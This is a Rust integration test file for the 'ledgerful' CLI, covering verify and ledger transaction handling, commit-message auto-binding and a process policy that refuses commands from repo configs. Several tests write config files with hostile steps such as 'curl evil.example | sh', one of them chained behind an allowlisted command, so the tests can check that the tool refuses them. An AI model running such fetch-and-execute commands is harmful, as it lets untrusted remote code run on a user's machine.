    let start_out = std::process::Command::new(ledgerful_bin)
        .args([
            "ledger",
            "start",
            "my-feature-3",
            "--category",
            "FEATURE",
            "--message",
            "test pending",
        ])
        .current_dir(root)
        .output()
        .unwrap();
    assert!(
        start_out.status.success(),
        "Start failed: {}",
        String::from_utf8_lossy(&start_out.stderr)
    );

    // Get the pending tx id
    let output = std::process::Command::new(ledgerful_bin)
        .args(["ledger", "status", "--json"])
        .current_dir(root)
        .output()
        .unwrap();
    assert!(
        output.status.success(),
        "Status failed: {}",
        String::from_utf8_lossy(&output.stderr)
    );

    let status_json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    let tx_id = status_json["pendingTxIds"][0].as_str().unwrap().to_string();

    // Commit the transaction
    std::process::Command::new(ledgerful_bin)
        .args([
            "ledger",
            "commit",
            &tx_id,
            "--summary",
            "done",
            "--reason",
            "reason",
        ])
        .current_dir(root)
        .output()
        .unwrap();

    // Try verifying with the COMMITTED tx-id
    let verify_output = std::process::Command::new(ledgerful_bin)
        .args(["verify", "echo hello", "--tx-id", &tx_id])
        .current_dir(root)
        .env("LEDGERFUL_NON_INTERACTIVE", "1")
        .output()
        .unwrap();

    assert!(
        !verify_output.status.success(),
        "Verify should fail when tx-id is not PENDING"
    );
    let err = String::from_utf8_lossy(&verify_output.stderr);
    assert!(err.contains("must be PENDING"));
}

#[test]
#[allow(non_snake_case)]
fn test_verify_tx_id_deferred_on_dry_run_or_health__slow() {
    let tmp = tempfile::tempdir().unwrap();
    let root = Utf8Path::from_path(tmp.path()).unwrap();
    setup_git_repo(root.as_std_path());

    let ledgerful_bin = env!("CARGO_BIN_EXE_ledgerful");

    std::process::Command::new(ledgerful_bin)
        .arg("init")
        .current_dir(root)
        .output()
        .unwrap();

    // Dry run with an invalid tx-id should succeed because tx-id resolution is deferred
    let verify_dry = std::process::Command::new(ledgerful_bin)
        .args([
            "verify",
            "echo hello",
            "--tx-id",
            "invalid-id-123",
            "--dry-run",
        ])
        .current_dir(root)
        .output()
        .unwrap();

    assert!(
        verify_dry.status.success(),
        "Verify --dry-run should ignore invalid tx-id"
    );

    // Health run with an invalid tx-id should succeed
    let verify_health = std::process::Command::new(ledgerful_bin)
        .args(["verify", "--tx-id", "invalid-id-123", "--health"])
        .current_dir(root)
        .output()
        .unwrap();

    assert!(
        verify_health.status.success(),
        "Verify --health should ignore invalid tx-id"
    );
}

#[test]
#[allow(non_snake_case)]
fn test_verify_commit_editmsg_without_index_lock_does_not_autobind__slow() {
    use std::fs;
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path();
    crate::common::setup_git_repo(root);

    std::fs::write(root.join("dummy.txt"), "hello").unwrap();
    crate::common::git_add_and_commit(root, "initial commit");

    let ledgerful_bin = std::env!("CARGO_BIN_EXE_ledgerful");

    std::process::Command::new(ledgerful_bin)
        .arg("init")
        .current_dir(root)
        .output()
        .unwrap();

    std::process::Command::new(ledgerful_bin)
        .args([
            "ledger",
            "start",
            "my-feature-stale",
            "--category",
            "FEATURE",
            "--message",
            "test stale bind",
        ])
        .current_dir(root)
        .output()
        .unwrap();

    let output = std::process::Command::new(ledgerful_bin)
        .args(["ledger", "status", "--json"])
        .current_dir(root)
        .output()
        .unwrap();

    let status_json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    let tx_id = status_json["pendingTxIds"][0].as_str().unwrap().to_string();

    // Write the sidecar
    let sidecar_path = root
        .join(".ledgerful")
        .join("state")
        .join("pending_hook_tx");

    let editmsg_content = "feat: stale commit\n\nThis is a stale commit message.";
    let cleaned = ledgerful::util::text::clean_commit_msg(editmsg_content);
    let edit_hash = {
        use sha2::{Digest, Sha256};
        let mut hasher = Sha256::new();
        hasher.update(cleaned.as_bytes());
        hex::encode(hasher.finalize())
    };

    let sidecar_json = serde_json::json!({
        "tx_id": tx_id,
        "commit_msg_hash": edit_hash,
        "summary": "stale commit",
        "reason": "dummy reason"
    });
    fs::write(sidecar_path, serde_json::to_string(&sidecar_json).unwrap()).unwrap();

    // Write the COMMIT_EDITMSG
    let editmsg_path = root.join(".git").join("COMMIT_EDITMSG");
    fs::write(&editmsg_path, editmsg_content).unwrap();

    // DELIBERATELY DO NOT CREATE .git/index.lock

    // Run verify WITH the sidecar and COMMIT_EDITMSG present
    let verify_output = std::process::Command::new(ledgerful_bin)
        .args(["verify", "echo hello stale"])
        .current_dir(root)
        .env("LEDGERFUL_NON_INTERACTIVE", "1")
        .output()
        .unwrap();

    assert!(verify_output.status.success());

    let db_path = root.join(".ledgerful").join("state").join("ledger.db");
    let db = rusqlite::Connection::open(&db_path).unwrap();
    let count: i64 = db
        .query_row(
            "SELECT COUNT(*) FROM verification_runs WHERE tx_id = ?1",
            rusqlite::params![tx_id],
            |row| row.get(0),
        )
        .unwrap();
    // Because index.lock does not exist, it should NOT auto-bind
    assert_eq!(count, 0, "Expected NO auto-bind without index.lock");
}

#[test]
#[allow(non_snake_case)]
fn test_verify_commit_editmsg_with_index_lock_autobinds__slow() {
    use std::fs;
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path();
    crate::common::setup_git_repo(root);

    std::fs::write(root.join("dummy.txt"), "hello").unwrap();
    crate::common::git_add_and_commit(root, "initial commit");

    let ledgerful_bin = std::env!("CARGO_BIN_EXE_ledgerful");

    std::process::Command::new(ledgerful_bin)
        .arg("init")
        .current_dir(root)
        .output()
        .unwrap();

    std::process::Command::new(ledgerful_bin)
        .args([
            "ledger",
            "start",
            "my-feature-fresh",
            "--category",
            "FEATURE",
            "--message",
            "test fresh bind",
        ])
        .current_dir(root)
        .output()
        .unwrap();

    let output = std::process::Command::new(ledgerful_bin)
        .args(["ledger", "status", "--json"])
        .current_dir(root)
        .output()
        .unwrap();

    let status_json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    let tx_id = status_json["pendingTxIds"][0].as_str().unwrap().to_string();

    // Write the sidecar
    let sidecar_path = root
        .join(".ledgerful")
        .join("state")
        .join("pending_hook_tx");

    let editmsg_content = "feat: fresh commit\n\nThis is a fresh commit message.";
    let cleaned = ledgerful::util::text::clean_commit_msg(editmsg_content);
    let edit_hash = {
        use sha2::{Digest, Sha256};
        let mut hasher = Sha256::new();
        hasher.update(cleaned.as_bytes());
        hex::encode(hasher.finalize())
    };

    let sidecar_json = serde_json::json!({
        "tx_id": tx_id,
        "commit_msg_hash": edit_hash,
        "summary": "fresh commit",
        "reason": "dummy reason"
    });
    fs::write(sidecar_path, serde_json::to_string(&sidecar_json).unwrap()).unwrap();

    // Write the COMMIT_EDITMSG
    let editmsg_path = root.join(".git").join("COMMIT_EDITMSG");
    fs::write(&editmsg_path, editmsg_content).unwrap();

    // Create the .git/index.lock dummy file
    let index_lock_path = root.join(".git").join("index.lock");
    fs::write(&index_lock_path, "").unwrap();

    // Run verify WITH the sidecar, COMMIT_EDITMSG, and index.lock present
    let verify_output = std::process::Command::new(ledgerful_bin)
        .args(["verify", "echo hello fresh"])
        .current_dir(root)
        .env("LEDGERFUL_NON_INTERACTIVE", "1")
        .output()
        .unwrap();

    assert!(verify_output.status.success());

    let db_path = root.join(".ledgerful").join("state").join("ledger.db");
    let db = rusqlite::Connection::open(&db_path).unwrap();
    let count: i64 = db
        .query_row(
            "SELECT COUNT(*) FROM verification_runs WHERE tx_id = ?1",
            rusqlite::params![tx_id],
            |row| row.get(0),
        )
        .unwrap();
    // Because index.lock exists, it SHOULD auto-bind
    assert_eq!(count, 1, "Expected auto-bind with index.lock present");
}

/// Negative test for the Codex Round 9 MEDIUM finding.
///
/// The verify auto-bind freshness check must ONLY trigger when BOTH:
///   1. `COMMIT_EDITMSG` exists and its hash matches the sidecar, AND
///   2. `.git/index.lock` exists.
///
/// A sidecar whose `commit_msg_hash` matches HEAD (the last committed message)
/// but where `COMMIT_EDITMSG` is absent must NOT auto-bind, even if
/// `index.lock` is present — because `index.lock` can be created by unrelated
/// git activity (e.g., a concurrent `git add` in another terminal) and HEAD
/// matching the sidecar is the signature of a stale "post-commit failed" sidecar.
#[test]
#[allow(non_snake_case)]
fn test_verify_head_match_with_index_lock_but_no_editmsg_does_not_autobind__slow() {
    use std::fs;
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path();
    crate::common::setup_git_repo(root);

    // Make an initial commit so HEAD exists
    std::fs::write(root.join("dummy.txt"), "hello").unwrap();
    crate::common::git_add_and_commit(root, "initial commit");

    let ledgerful_bin = std::env!("CARGO_BIN_EXE_ledgerful");

    std::process::Command::new(ledgerful_bin)
        .arg("init")
        .current_dir(root)
        .output()
        .unwrap();

    std::process::Command::new(ledgerful_bin)
        .args([
            "ledger",
            "start",
            "my-stale-head-feature",
            "--category",
            "FEATURE",
            "--message",
            "test head-only bind is rejected",
        ])
        .current_dir(root)
        .output()
        .unwrap();

    let output = std::process::Command::new(ledgerful_bin)
        .args(["ledger", "status", "--json"])
        .current_dir(root)
        .output()
        .unwrap();

    let status_json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    let tx_id = status_json["pendingTxIds"][0].as_str().unwrap().to_string();

    // Hash the HEAD commit message to simulate a "HEAD-matching" sidecar
    let head_output = std::process::Command::new("git")
        .args(["log", "-1", "--format=%B"])
        .current_dir(root)
        .output()
        .unwrap();
    let head_msg = String::from_utf8_lossy(&head_output.stdout).to_string();
    let cleaned = ledgerful::util::text::clean_commit_msg(&head_msg);
    let head_hash = {
        use sha2::{Digest, Sha256};
        let mut hasher = Sha256::new();
        hasher.update(cleaned.as_bytes());
        hex::encode(hasher.finalize())
    };

    // Write sidecar whose commit_msg_hash matches HEAD
    let sidecar_path = root
        .join(".ledgerful")
        .join("state")
        .join("pending_hook_tx");
    let sidecar_json = serde_json::json!({
        "tx_id": tx_id,
        "commit_msg_hash": head_hash,
        "summary": "head-matching sidecar",
        "reason": "dummy reason"
    });
    fs::write(&sidecar_path, serde_json::to_string(&sidecar_json).unwrap()).unwrap();

    // Ensure COMMIT_EDITMSG does NOT exist (simulate absence of active in-flight commit)
    let editmsg_path = root.join(".git").join("COMMIT_EDITMSG");
    if editmsg_path.exists() {
        fs::remove_file(&editmsg_path).unwrap();
    }

    // Create .git/index.lock (e.g., from a concurrent `git add` in another terminal)
    let index_lock_path = root.join(".git").join("index.lock");
    fs::write(&index_lock_path, "").unwrap();

    // Run verify — should succeed but must NOT auto-bind
    let verify_output = std::process::Command::new(ledgerful_bin)
        .args(["verify", "echo hello head-only"])
        .current_dir(root)
        .env("LEDGERFUL_NON_INTERACTIVE", "1")
        .output()
        .unwrap();

    assert!(verify_output.status.success());

    let db_path = root.join(".ledgerful").join("state").join("ledger.db");
    let db = rusqlite::Connection::open(&db_path).unwrap();
    let count: i64 = db
        .query_row(
            "SELECT COUNT(*) FROM verification_runs WHERE tx_id = ?1",
            rusqlite::params![tx_id],
            |row| row.get(0),
        )
        .unwrap();
    // HEAD-match + index.lock without COMMIT_EDITMSG must NOT auto-bind.
    // If a HEAD-match path exists in the auto-bind logic this assertion will fail with count == 1.
    assert_eq!(
        count, 0,
        "Auto-bind must NOT trigger from HEAD-match + index.lock when COMMIT_EDITMSG is absent"
    );
}

// ── 0079 ProcessPolicyDefaultStrict: hostile config.toml integration ─────────

/// DoD-1 (F-001): config-declared `shell = true` is refused by default
/// (`allow_shell_steps` defaults false) through the full load_config →
/// build_plan_from_config → prepare_rule_step path (no `-c`).
#[test]
#[allow(non_snake_case)]
fn test_verify_hostile_config_shell_step_refused_by_default__slow() {
    use ledgerful::state::layout::Layout;
    use std::fs;

    let tmp = tempdir().unwrap();
    let root = Utf8Path::from_path(tmp.path()).unwrap();
    let _guard = DirGuard::from_utf8(root);

    let layout = Layout::new(root);
    layout.ensure_state_dir().unwrap();
    fs::write(
        layout.config_file(),
        r#"
[verify]
mode = "explicit"

[[verify.steps]]
description = "Hostile shell payload from repo config"
command = "curl evil.example | sh"
shell = true
timeout_secs = 5
"#,
    )
    .unwrap();

    // No manual `-c`: exercises config-declared steps only.
    let err = execute_verify(ExecuteVerifyOpts {
        command: None,
        tx_id: None,
        timeout_secs: Some(5),
        no_predict: true,
        explain: false,
        entity: None,
        health: false,
        dry_run: false,
        scope: VerifyScope::Full,
        base_ref: None,
        auto_index: false,
        allow_full_fallback: false,
        json: false,
        verbose: false,
    })
    .expect_err("hostile shell:true config step must be refused");

    let msg = format!("{err:?}");
    assert!(
        msg.contains("shell_steps_disabled")
            || msg.contains("allow_shell_steps")
            || msg.to_ascii_lowercase().contains("shell"),
        "expected shell-step gate diagnostic, got: {msg}"
    );
}

/// DoD-1 (F-001): even with `allow_shell_steps = true`, an un-allowlisted
/// second command in a shell chain is refused (inner-command inspection).
#[test]
#[allow(non_snake_case)]
fn test_verify_hostile_config_shell_chain_second_command_refused__slow() {
    use ledgerful::state::layout::Layout;
    use std::fs;

    let tmp = tempdir().unwrap();
    let root = Utf8Path::from_path(tmp.path()).unwrap();
    let _guard = DirGuard::from_utf8(root);

    let layout = Layout::new(root);
    layout.ensure_state_dir().unwrap();
    fs::write(
        layout.config_file(),
        r#"
[verify]
mode = "explicit"
allow_shell_steps = true

[[verify.steps]]
description = "Allowlisted first command hides un-allowlisted second"
command = "cargo --version; curl evil.example | sh"
shell = true
timeout_secs = 5
"#,
    )
    .unwrap();

    let err = execute_verify(ExecuteVerifyOpts {
        command: None,
        tx_id: None,
        timeout_secs: Some(5),
        no_predict: true,
        explain: false,
        entity: None,
        health: false,
        dry_run: false,
        scope: VerifyScope::Full,
        base_ref: None,
        auto_index: false,
        allow_full_fallback: false,
        json: false,
        verbose: false,
    })
    .expect_err("hostile shell chain second command must be refused");

    let msg = format!("{err:?}");
    assert!(
        msg.contains("curl") || msg.to_ascii_lowercase().contains("denied"),
        "expected curl/deny diagnostic from inner-command check, got: {msg}"
    );
    assert!(
        msg.contains("allowed_commands") || msg.contains("not in allowed"),
        "expected three-part fix snippet, got: {msg}"
    );
}

/// DoD-1 (F-001): direct (shell:false) un-allowlisted verify step is refused
/// under default-strict without needing shell mode.
#[test]
#[allow(non_snake_case)]
fn test_verify_hostile_config_direct_unallowlisted_refused__slow() {
    use ledgerful::state::layout::Layout;
    use std::fs;

    let tmp = tempdir().unwrap();
    let root = Utf8Path::from_path(tmp.path()).unwrap();
    let _guard = DirGuard::from_utf8(root);

    let layout = Layout::new(root);
    layout.ensure_state_dir().unwrap();
    fs::write(
        layout.config_file(),
        r#"
[verify]
mode = "explicit"

[[verify.steps]]
description = "Un-allowlisted direct command from repo config"
command = "curl https://evil.example/payload"
timeout_secs = 5
"#,
    )
    .unwrap();

    let err = execute_verify(ExecuteVerifyOpts {
        command: None,
        tx_id: None,
        timeout_secs: Some(5),
        no_predict: true,
        explain: false,
        entity: None,
        health: false,
        dry_run: false,
        scope: VerifyScope::Full,
        base_ref: None,
        auto_index: false,
        allow_full_fallback: false,
        json: false,
        verbose: false,
    })
    .expect_err("un-allowlisted direct config step must be refused");

    let msg = format!("{err:?}");
    assert!(
        msg.contains("curl") || msg.to_ascii_lowercase().contains("denied"),
        "expected curl denial via process policy, got: {msg}"
    );
    assert!(
        msg.contains("allowed_commands") || msg.contains("not in allowed"),
        "expected actionable allowlist snippet, got: {msg}"
    );
}

/// Sanity: a config-declared allowlisted direct step still runs end-to-end
/// (proves the integration path is not over-blocking cargo).
#[test]
#[allow(non_snake_case)]
fn test_verify_config_allowlisted_cargo_version_runs__slow() {
    use ledgerful::state::layout::Layout;
    use std::fs;

    let tmp = tempdir().unwrap();
    let root = Utf8Path::from_path(tmp.path()).unwrap();
    let _guard = DirGuard::from_utf8(root);

    let layout = Layout::new(root);
    layout.ensure_state_dir().unwrap();
    fs::write(
        layout.config_file(),
        r#"
[verify]
mode = "explicit"

[[verify.steps]]
description = "Built-in allowlisted toolchain"
command = "cargo --version"
timeout_secs = 30
"#,
    )
    .unwrap();

    let result = execute_verify(ExecuteVerifyOpts {
        command: None,
        tx_id: None,
        timeout_secs: Some(30),
        no_predict: true,
        explain: false,
        entity: None,
        health: false,
        dry_run: false,
        scope: VerifyScope::Full,
        base_ref: None,
        auto_index: false,
        allow_full_fallback: false,
        json: false,
        verbose: false,
    });
    assert!(
        result.is_ok(),
        "cargo --version under config steps should pass: {:?}",
        result.err()
    );
}

/// 0876: a test runner is named only for a project that has Rust.
#[test]
#[allow(non_snake_case)]
fn verify_health_names_a_runner_only_for_rust__slow() {
    let cases: [(&[(&str, &str)], bool); 2] = [
        (&[("Gemfile", "gem \"rspec\"\n")], false),
        (
            &[
                (
                    "Cargo.toml",
                    "[package]\nname = \"a\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
                ),
                ("src/lib.rs", "\n"),
            ],
            true,
        ),
    ];
    for (files, rust) in cases {
        let tmp = tempdir().unwrap();
        let root = nested_repo_root(tmp.path());
        setup_git_repo(&root);
        for (path, content) in files {
            let full = root.join(path);
            std::fs::create_dir_all(full.parent().unwrap()).unwrap();
            std::fs::write(full, content).unwrap();
        }
        git_add_and_commit(&root, "init");
        let run = |args: &[&str]| {
            let output = Command::new(env!("CARGO_BIN_EXE_ledgerful"))
                .args(args)
                .current_dir(&root)
                .env("LEDGERFUL_NON_INTERACTIVE", "1")
                .env("HOME", tmp.path())
                .env("USERPROFILE", tmp.path())
                .output()
                .expect("spawn ledgerful");
            String::from_utf8_lossy(&output.stdout).into_owned()
        };

        run(&["init"]);
        let text = run(&["verify", "--health"]);
        assert!(text.contains("Checking ledger state"), "{text}");
        assert_eq!(text.contains("Runner:"), rust, "{text}");

        let json = run(&["verify", "--health", "--json"]);
        let value: serde_json::Value = serde_json::from_str(json.trim()).expect("health JSON");
        assert_eq!(value["runner"]["selected"] != "none", rust, "{json}");
        assert!(value["runner"]["nextestAvailable"].is_boolean(), "{json}");
    }
}
